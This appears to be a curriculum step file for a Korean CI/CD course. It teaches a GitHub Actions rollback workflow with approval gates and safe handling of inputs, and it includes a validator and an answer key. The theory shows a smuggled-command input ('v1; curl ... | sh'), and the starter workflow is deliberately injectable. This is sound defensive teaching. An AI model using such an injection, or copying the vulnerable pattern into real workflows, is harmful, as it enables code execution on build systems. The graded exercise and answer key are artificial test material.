import type { CurriculumStep } from '@/types/curriculum'
import { jobOf } from '@/lib/workflow-sim'
import { PROTECTED, RUNS_ON_RULE, WORKFLOW_GRADING_NOTE, cicdLocalPractice, environmentOf, hasEnv } from './cicd-shared'

const ROLLBACK_FILE = '.github/workflows/rollback.yml'

export const cicd_5_3: CurriculumStep = {
  id: 'cicd-5-3',
  title: 'CD: 환경과 승인 · 이전 버전으로 롤백',
  order: 2053,
  category: 'advanced',
  content: {
    mission:
      '배포한 버전에 문제가 생겼을 때 이전 버전 이미지로 되돌리는 `rollback.yml` 을 만드세요. Actions 탭에서 버전(`v1.1.0` 등)을 입력해 실행하고, production 승인을 거친 뒤 `./scripts/deploy.sh production <버전>` 을 실행합니다.',
    theory: `
      ## 롤백

      **롤백은 문제가 생긴 배포를 이전에 잘 되던 버전으로 되돌리는 것입니다.** 묶음 4 에서 태그마다 이미지(\`ghcr.io/...:1.1.0\`)를 남겨 두었으므로, 코드를 고치지 않고 이전 이미지를 다시 배포하면 됩니다.

      ## workflow_dispatch 의 inputs

      **\`inputs\` 는 수동 실행 버튼을 누를 때 입력받는 값입니다.**

      \`\`\`yaml
      on:
        workflow_dispatch:
          inputs:
            version:
              description: '되돌릴 버전 (예: v1.1.0)'
              required: true
              type: string
      \`\`\`

      Actions 탭 → Run workflow 를 누르면 \`version\` 입력 칸이 나옵니다. 워크플로 안에서는 \`\${{ inputs.version }}\` 으로 읽습니다.

      ## 입력값도 env 로 넘긴다

      \`\`\`yaml
      # ✗ 입력한 글자가 명령에 그대로 끼워진다
      - run: ./scripts/deploy.sh production \${{ inputs.version }}

      # ✓
      - run: ./scripts/deploy.sh production "$VERSION"
        env:
          VERSION: \${{ inputs.version }}
      \`\`\`

      \`\${{ }}\` 는 명령을 실행하기 전에 글자 그대로 바꿔 넣습니다. 누군가 버전 칸에 \`v1; curl 나쁜주소 | sh\` 를 넣으면 그 명령까지 실행됩니다(스크립트 주입). 시크릿과 마찬가지로 env 로 넘기면 셸이 값으로만 다룹니다.

      ## 형식 확인

      \`\`\`yaml
      rollback:
        if: startsWith(inputs.version, 'v')
      \`\`\`

      \`v\` 로 시작하지 않는 값(오타 등)이면 job 을 건너뜁니다.

      ## 롤백도 승인을 거친다

      롤백도 production 배포이므로 \`environment: production\` 을 붙입니다. 같은 승인 규칙과 production 시크릿이 적용됩니다.
    `,
    objectives: [
      'workflow_dispatch 의 inputs 로 값을 입력받기',
      '입력값을 run 에 직접 넣으면 생기는 스크립트 주입 설명하기',
      'env 로 입력값을 넘겨 안전하게 쓰기',
      '롤백도 production 환경 승인을 거치게 하기'
    ],
    exercise: `
1. \`on.workflow_dispatch.inputs.version\` 을 \`required: true\`, \`type: string\` 으로 만드세요.
2. \`rollback\` job: \`if: startsWith(inputs.version, 'v')\`, \`environment: production\`.
3. 단계: \`run: ./scripts/deploy.sh production "$VERSION"\`, \`env: VERSION: \${{ inputs.version }}\`.
    `.trim(),
    expectedOutput: 'v1.1.0 입력: 승인 전 ⏸ → 승인 후 성공 / 1.1.0 (v 없음): 건너뜀 / push: 실행 안 됨',
    localPractice: cicdLocalPractice(`1. 5-1 의 환경 설정(\`production\` + Required reviewers)과 \`scripts/deploy.sh\` 가 있어야 합니다.
2. 에디터의 \`rollback.yml\` 을 넣고 main 에 push 합니다 (수동 실행 버튼은 기본 브랜치에 있는 워크플로만 보입니다).
3. Actions → Rollback → **Run workflow** → version 에 \`v0.1.0\` 입력 → 실행 → 승인.
4. 로그에서 \`deploy production v0.1.0\` 이 출력되는지 확인합니다.`),
    localPracticeKind: 'github'
  },
  initialFiles: [
    {
      name: 'rollback.yml',
      path: ROLLBACK_FILE,
      language: 'yaml',
      content: `name: Rollback

# TODO: 수동 실행만 하고, 되돌릴 버전(version)을 꼭 입력받으세요.
on:
  workflow_dispatch:

permissions:
  contents: read

jobs:
  rollback:
    # TODO: 버전이 v 로 시작할 때만 실행하세요.
    # TODO: production 환경 승인을 거치세요.
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v6
      # TODO: 입력값을 run 에 직접 쓰지 말고 env(VERSION)로 넘기세요.
      - run: ./scripts/deploy.sh production \${{ inputs.version }}
`
    }
  ],
  validator: {
    staticChecks: [],
    dynamicChecks: [],
    workflow: {
      kind: 'workflow',
      file: ROLLBACK_FILE,
      scenarios: [
        { scenario: { name: 'v1.1.0 으로 롤백 (승인 전)', event: 'workflow_dispatch', inputs: { version: 'v1.1.0' }, protectedEnvironments: PROTECTED }, expect: { triggered: true, jobs: { rollback: 'waiting' } } },
        { scenario: { name: 'v1.1.0 으로 롤백 (승인함)', event: 'workflow_dispatch', inputs: { version: 'v1.1.0' }, protectedEnvironments: PROTECTED, approved: ['production'] }, expect: { triggered: true, jobs: { rollback: 'success' } } },
        { scenario: { name: '1.1.0 입력 (v 빠짐)', event: 'workflow_dispatch', inputs: { version: '1.1.0' }, protectedEnvironments: PROTECTED, approved: ['production'] }, expect: { jobs: { rollback: 'skipped' } } },
        { scenario: { name: 'main 에 push', event: 'push', ref: 'refs/heads/main', protectedEnvironments: PROTECTED }, expect: { triggered: false } }
      ],
      rules: [
        RUNS_ON_RULE,
        {
          message: 'workflow_dispatch.inputs.version 을 required: true 로 만드세요.',
          check: (wf) => {
            const inputs = wf.on.workflow_dispatch?.inputs as Record<string, Record<string, unknown>> | undefined
            return inputs?.version?.required === true
          }
        },
        {
          message: 'rollback job 에 environment: production 을 적으세요 (롤백도 승인을 거칩니다).',
          check: (wf) => environmentOf(wf, 'rollback').name === 'production'
        },
        {
          message: 'run 에 ${{ inputs.version }} 을 직접 쓰지 마세요. 단계 env 에 VERSION: ${{ inputs.version }} 을 두고 "$VERSION" 으로 읽습니다.',
          check: (wf) => (jobOf(wf, 'rollback').steps ?? []).every((step) => !/inputs\./.test(String(step.run ?? '')))
        },
        {
          message: 'env 의 VERSION 에 ${{ inputs.version }} 을 넣고, ./scripts/deploy.sh production "$VERSION" 을 실행하세요.',
          check: (wf) => {
            const job = jobOf(wf, 'rollback')
            const runsDeploy = (job.steps ?? []).some((step) => /\.\/scripts\/deploy\.sh production "?\$\{?VERSION\}?"?/.test(String(step.run ?? '')))
            return runsDeploy && hasEnv(job, 'VERSION', /\$\{\{\s*inputs\.version\s*\}\}/)
          }
        }
      ]
    }
  },
  hints: [
    {
      level: 1,
      content: '`inputs:` 는 `workflow_dispatch:` 아래 한 칸 더 들여서 쓰고, 그 아래에 입력 이름(`version:`)과 설정(`required`, `type`, `description`)을 둡니다.'
    },
    {
      level: 2,
      content: `${WORKFLOW_GRADING_NOTE}

이 스텝의 시나리오 (production 에 승인자가 설정된 저장소):
- v1.1.0 으로 수동 실행 → 승인 전 ⏸, 승인 후 성공
- 1.1.0 (v 빠짐) → rollback 건너뜀
- main 에 push → 실행 안 됨`
    },
    {
      level: 3,
      content: '정답 예시입니다.',
      codeSnippet: `# .github/workflows/rollback.yml
name: Rollback

on:
  workflow_dispatch:
    inputs:
      version:
        description: '되돌릴 버전 (예: v1.1.0)'
        required: true
        type: string

permissions:
  contents: read

jobs:
  rollback:
    if: startsWith(inputs.version, 'v')
    runs-on: ubuntu-latest
    environment:
      name: production
      url: https://api.example.com
    steps:
      - uses: actions/checkout@v6
      - run: ./scripts/deploy.sh production "$VERSION"
        env:
          VERSION: \${{ inputs.version }}
`
    }
  ]
}
